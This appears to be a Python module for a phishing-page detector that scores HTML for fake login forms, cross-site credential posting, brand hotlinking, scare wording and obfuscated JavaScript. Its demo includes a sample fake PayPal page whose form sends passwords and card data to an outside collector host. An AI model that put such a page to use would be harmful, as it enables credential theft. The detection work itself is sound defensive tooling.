"""
html_analyzer.py - AstroWeb page content analyzer.

Looks INSIDE a web page's HTML for phishing-kit warning signs: fake login forms,
passwords sent to other sites, brand logos copied from the real company,
scare wording, hidden iframes and obfuscated JavaScript.

"""

from __future__ import annotations

import importlib.util
import re
from dataclasses import asdict
from urllib.parse import urljoin, urlsplit

import tldextract
from bs4 import BeautifulSoup

from detection.domain_checker import MATCH, TRUSTED_DOMAINS, check_domain
from detection.url_detection import (
    DANGEROUS_AT, SUSPICIOUS_AT, Finding, URLValidationError, normalize_url,
)
# Settings
MAX_HTML_CHARS = 1_000_000          # analyse at most ~1 MB of HTML (protects the server)

# Scare / urgency wording used by phishing pages. Flexible spacing and word choice.
SCARE_PATTERNS = {
    "verify your account":       r"verify\s+your\s+(account|identity|information|details)",
    "confirm your password":     r"confirm\s+your\s+(password|identity|account|details)",
    "account suspended":         r"account\s+(has\s+been\s+|is\s+|was\s+)?(suspended|locked|limited|disabled|restricted)",
    "unusual activity":          r"unusual\s+(activity|sign[\s-]?in|login|transaction)",
    "act immediately":           r"(log\s?in|sign\s?in|act|respond|verify)\s+(immediately|now|urgently)",
    "update your payment":       r"update\s+your\s+(payment|billing|card|bank)",
    "account will be closed":    r"account\s+will\s+be\s+(closed|deleted|suspended|terminated)",
    "deadline pressure":         r"within\s+(24|48|72)\s+hours",
}
_SCARE_REGEX = {label: re.compile(p, re.IGNORECASE) for label, p in SCARE_PATTERNS.items()}

# Input fields that harvest financial or identity data (checked in name/id/placeholder/autocomplete).
SENSITIVE_FIELDS = {
    "card number":   r"card.?(number|no)|cc.?(num|number)|cardnumber|cc-number",
    "card CVV":      r"\b(cvv|cvc|csc)\b|security.?code|cc-csc",
    "card expiry":   r"exp(iry|iration)?.?(date|month|year)|cc-exp",
    "OTP code":      r"\botp\b|one.?time|verification.?code|auth.?code",
    "PIN":           r"\bpin\b|mpin|transaction.?pin",
    "ID number":     r"\bssn\b|social.?security|citizenship|national.?id|passport",
}
_SENSITIVE_REGEX = {label: re.compile(p, re.IGNORECASE) for label, p in SENSITIVE_FIELDS.items()}

_OBFUSCATION = re.compile(r"\b(eval|atob|unescape|escape)\s*\(|String\.fromCharCode|document\.write\s*\(")
_LONG_BASE64 = re.compile(r"[A-Za-z0-9+/]{300,}={0,2}")
_BLOCK_DEVTOOLS = re.compile(r"contextmenu|keyCode\s*={2,3}\s*123|key\s*={2,3}\s*['\"]F12['\"]", re.IGNORECASE)
_META_REFRESH_URL = re.compile(r"url\s*=\s*['\"]?([^'\";]+)", re.IGNORECASE)
_BRAND_REGEX = re.compile(r"\b(" + "|".join(map(re.escape, TRUSTED_DOMAINS)) + r")\b", re.IGNORECASE)

_OFFICIAL_OWNER = {d: brand for brand, domains in TRUSTED_DOMAINS.items() for d in domains}
_EXTRACT = tldextract.TLDExtract(suffix_list_urls=(), cache_dir=None)   # offline

# lxml is about 5x faster than Python's built-in parser. Used automatically if installed.
_PARSER = "lxml" if importlib.util.find_spec("lxml") else "html.parser"
# Helpers
def _site(host: str | None) -> str | None:
    """Registered domain: 'login.paypal.com' -> 'paypal.com'."""
    if not host:
        return None
    return _EXTRACT(host).top_domain_under_public_suffix or host.lower()


def _resolve(base: str, link: object):
    """Safely resolve a URL, returning None if it is malformed."""
    try:
        return urlsplit(urljoin(base, str(link)))
    except (TypeError, ValueError):
        return None


def _attr(tag, name: str) -> str:
    """Safe attribute read: always a lowercase string (bs4 can return lists or None)."""
    value = tag.get(name, "")
    if isinstance(value, list):
        value = " ".join(value)
    return str(value).strip().lower()


def _input_type(tag) -> str:
    return _attr(tag, "type") or "text"


def _field_label(tag) -> str:
    return " ".join(_attr(tag, a) for a in ("name", "id", "placeholder", "autocomplete", "aria-label"))


def _is_hidden_frame(tag) -> bool:
    style = _attr(tag, "style").replace(" ", "")
    return (
        tag.has_attr("hidden")
        or "display:none" in style
        or "visibility:hidden" in style
        or _attr(tag, "width") in {"0", "1", "0px", "1px"}
        or _attr(tag, "height") in {"0", "1", "0px", "1px"}
    )


def _empty_report(page_url: object) -> dict:
    return {
        "url": page_url if isinstance(page_url, str) else repr(page_url),
        "domain": None,
        "title": "",
        "risk_score": 0,
        "status": "invalid",
        "issues": [],
        "findings": [],
        "stats": {},
        "error": None,
    }

# Public function
def analyze_html(html: object, page_url: object) -> dict:
    """
    Analyse page HTML and return a JSON-friendly report:

        {
          "url", "domain", "title",
          "risk_score": 0 to 100,
          "status": "safe" | "suspicious" | "dangerous" | "invalid",
          "issues": [plain messages],
          "findings": [{code, message, severity, points}, ...],
          "stats": {forms, password_fields, links, iframes, scripts},
          "error": message when status is "invalid", else None
        }
    """
    report = _empty_report(page_url)

    # Validate input
    if isinstance(html, bytes):
        html = html.decode("utf-8", errors="replace")
    if not isinstance(html, str):
        report["error"] = "HTML must be text."
        return report
    try:
        normalized, _ = normalize_url(page_url)
        page = urlsplit(normalized)
        page_host = page.hostname
    except (URLValidationError, ValueError) as exc:
        report["error"] = str(exc) if isinstance(exc, URLValidationError) else "Invalid page URL."
        return report
    if not page_host:
        report["error"] = "The page URL has no domain name."
        return report

    findings: list[Finding] = []

    def add(code: str, message: str, severity: str, points: int) -> None:
        findings.append(Finding(code, message, severity, points))

    if len(html) > MAX_HTML_CHARS:
        html = html[:MAX_HTML_CHARS]
        add("truncated", f"Page is very large; only the first {MAX_HTML_CHARS:,} characters were analysed.", "info", 0)

    soup = BeautifulSoup(html, _PARSER)
    script_count = len(soup.find_all("script"))
    page_site = _site(page_host)
    page_brand = check_domain(normalized)
    official_brand = page_brand["brand_match"] if page_brand["status"] == MATCH else None

    # Collect script text first, then strip non-visible tags so text checks only see what users see.
    inline_js = "\n".join(s.get_text() for s in soup.find_all("script") if not s.get("src"))
    handler_js = " ".join(
        f"{k}={v}"
        for tag in soup.find_all(True)
        for k, v in tag.attrs.items()
        if k.lower().startswith("on")
    )
    title = soup.title.get_text(" ", strip=True) if soup.title else ""
    if not title:
        og = soup.find("meta", attrs={"property": "og:title"})
        title = (og.get("content") or "").strip() if og else ""
    report["title"] = title[:300]

    # Password and sensitive fields
    inputs = soup.find_all("input")
    password_fields = [i for i in inputs if _input_type(i) == "password"]
    sensitive = sorted({
        label for i in inputs if _input_type(i) not in {"hidden", "submit", "button"}
        for label, rx in _SENSITIVE_REGEX.items() if rx.search(_field_label(i))
    })
    asks_secrets = bool(password_fields or sensitive)

    if password_fields:
        add("password_field", "Page asks for a password.", "medium", 15)
        if page.scheme == "http":
            add("password_over_http", "Password is requested over unencrypted HTTP.", "high", 25)
    if sensitive:
        add("sensitive_fields", f"Page asks for sensitive data: {', '.join(sensitive)}.", "high", 20)

    # Forms
    forms = soup.find_all("form")
    cross_site, cross_site_secret = set(), set()
    for form in forms:
        action = (form.get("action") or "").strip()
        form_has_secret = any(
            _input_type(i) == "password"
            or any(rx.search(_field_label(i)) for rx in _SENSITIVE_REGEX.values())
            for i in form.find_all("input")
        )
        lowered = action.lower()

        if lowered.startswith("mailto:"):
            add("mailto_form", "A form sends your data by email, a common phishing-kit trick.", "high", 35)
            continue
        if lowered.startswith(("javascript:", "data:")):
            add("script_form", "A form submits through a script or data URL, hiding where data goes.", "high", 25)
            continue
        if not action or action == "#":
            continue                                     # submits to the same page: normal

        destination = _resolve(normalized, action)
        if destination is None:
            continue
        dest_site = _site(destination.hostname)
        if dest_site and dest_site != page_site:
            (cross_site_secret if form_has_secret else cross_site).add(dest_site)
        if page.scheme == "https" and destination.scheme == "http":
            add("insecure_form", "A form on this secure page submits over unencrypted HTTP.", "high", 20)

    if cross_site_secret:
        add("secret_to_other_site",
            f"Login/payment form sends your data to another site: {', '.join(sorted(cross_site_secret))}.",
            "high", 40)
    if cross_site:
        add("form_other_site",
            f"Form submits to a different site: {', '.join(sorted(cross_site))}.", "medium", 15)

    # Brand impersonation
    brand_text = " ".join([
        title,
        " ".join(h.get_text(" ", strip=True) for h in soup.find_all(["h1", "h2"])[:5]),
        " ".join(_attr(img, "alt") for img in soup.find_all("img")[:20]),
    ])
    mentioned = {m.lower() for m in _BRAND_REGEX.findall(brand_text)} - {official_brand}
    for brand in sorted(mentioned):
        if asks_secrets:
            add("fake_brand_login",
                f"Looks like a {brand} login/payment page, but it is hosted on {page_site}, "
                f"not on {', '.join(sorted(TRUSTED_DOMAINS[brand]))}.", "high", 35)
        else:
            add("brand_mention", f"Mentions {brand} in its title or headings.", "low", 5)

    # Logos/icons copied straight from the real brand's servers (phishing kits do this a lot).
    hotlinked = set()
    for tag in soup.find_all(["img", "link", "script"]):
        src = tag.get("src") or (tag.get("href") if tag.name == "link" else None)
        if not src:
            continue
        resolved = _resolve(normalized, src)
        if resolved is None:
            continue
        owner = _OFFICIAL_OWNER.get(_site(resolved.hostname) or "")
        if owner and owner in mentioned and owner != official_brand:
            hotlinked.add(owner)
    if hotlinked:
        add("brand_assets",
            f"Loads images or files from {', '.join(sorted(hotlinked))}'s official servers "
            f"while hosted on {page_site}.", "medium", 15)

    # Scare wording
    for tag in soup(["script", "style", "noscript", "template"]):
        tag.decompose()
    page_text = soup.get_text(" ", strip=True)
    scare = [label for label, rx in _SCARE_REGEX.items() if rx.search(page_text)]
    if scare:
        add("scare_wording", f"Urgent or threatening wording: {', '.join(scare)}.",
            "medium" if len(scare) >= 2 else "low", min(len(scare) * 8, 25))

    # JavaScript tricks
    all_js = f"{inline_js}\n{handler_js}"
    obfuscation = sorted({m.group(0).split("(")[0].strip() for m in _OBFUSCATION.finditer(all_js)})
    if len(obfuscation) >= 2:
        add("obfuscated_js", f"Uses JavaScript obfuscation ({', '.join(obfuscation)}).", "medium", 15)
    if _LONG_BASE64.search(inline_js):
        add("encoded_blob", "Contains a large encoded data blob inside a script.", "low", 5)
    if _BLOCK_DEVTOOLS.search(all_js):
        add("blocks_inspection", "Tries to block right-click or developer tools so you can't inspect it.", "medium", 15)

    # Redirects
    for meta in soup.find_all("meta"):
        if _attr(meta, "http-equiv") == "refresh":
            match = _META_REFRESH_URL.search(meta.get("content") or "")
            resolved = _resolve(normalized, match.group(1).strip()) if match else None
            target = _site(resolved.hostname) if resolved else None
            if target and target != page_site:
                add("meta_redirect", f"Automatically redirects to another site: {target}.", "medium", 15)
            break

    # Iframes
    iframes = soup.find_all("iframe")
    if any(_is_hidden_frame(f) for f in iframes):
        add("hidden_iframe", "Contains a hidden iframe, often used to load content secretly.", "medium", 15)
    external_frames = set()
    for frame in iframes:
        src = frame.get("src")
        if not src:
            continue
        resolved = _resolve(normalized, src)
        if resolved is None:
            continue
        frame_site = _site(resolved.hostname)
        if frame_site and frame_site != page_site:
            external_frames.add(frame_site)
    if external_frames:
        add("external_iframe", f"Embeds content from: {', '.join(sorted(external_frames))}.", "low", 5)

    # Links
    links = soup.find_all("a")
    dead = [a for a in links if _attr(a, "href") in {"", "#", "#!", "javascript:void(0)", "javascript:void(0);"}]
    if len(links) >= 5 and len(dead) / len(links) > 0.5:
        add("dead_links", f"{len(dead)} of {len(links)} links go nowhere, typical of a copied fake page.",
            "medium", 10)

    hidden_inputs = [i for i in inputs if _input_type(i) == "hidden"]
    if len(hidden_inputs) > 10:
        add("many_hidden_fields", f"Unusually many hidden form fields ({len(hidden_inputs)}).", "low", 5)

    # Final score
    findings.sort(key=lambda f: f.points, reverse=True)
    score = min(sum(f.points for f in findings), 100)
    status = "dangerous" if score >= DANGEROUS_AT else "suspicious" if score >= SUSPICIOUS_AT else "safe"

    report.update(
        domain=page_site,
        risk_score=score,
        status=status,
        issues=[f.message for f in findings if f.points > 0],
        findings=[asdict(f) for f in findings],
        stats={
            "forms": len(forms),
            "password_fields": len(password_fields),
            "links": len(links),
            "iframes": len(iframes),
            "scripts": script_count,
        },
    )
    return report

# Command-line demo
if __name__ == "__main__":
    FAKE_PAYPAL = """
    <html><head><title>PayPal - Log In</title>
    <link rel="icon" href="https://www.paypal.com/favicon.ico"></head>
    <body oncontextmenu="return false">
      <img src="https://www.paypalobjects.com/logo.png" alt="PayPal">
      <h1>Your account has been suspended</h1>
      <p>We noticed unusual activity. Verify your account within 24 hours.</p>
      <form action="https://collector-api.ru/save.php" method="post">
        <input type="email" name="email"><input type="PASSWORD" name="pass">
        <input name="cc_number" placeholder="Card number"><input name="cvv">
        <button>Log In</button>
      </form>
      <a href="#">Help</a><a href="#">Privacy</a><a href="#">Legal</a><a href="#">Contact</a><a href="">Fees</a>
      <script>eval(atob("YWxlcnQoMSk="))</script>
    </body></html>"""

    NORMAL_BLOG = """
    <html><head><title>My Travel Blog</title></head>
    <body><h1>Trekking in Nepal</h1><p>Here is how I planned my trip.</p>
    <form action="/search"><input name="q"><button>Search</button></form>
    <a href="/about">About</a><a href="/posts">Posts</a></body></html>"""

    for name, html_text, url in [
        ("Fake PayPal page", FAKE_PAYPAL, "https://paypal-secure-login.xyz/signin"),
        ("Normal blog", NORMAL_BLOG, "https://myblog.com.np"),
    ]:
        r = analyze_html(html_text, url)
        print(f"\n{name}  ({url})\n  -> {r['status'].upper()} ({r['risk_score']}/100)  stats={r['stats']}")
        for f in r["findings"]:
            print(f"     [{f['severity']:<6}] +{f['points']:<2} {f['message']}")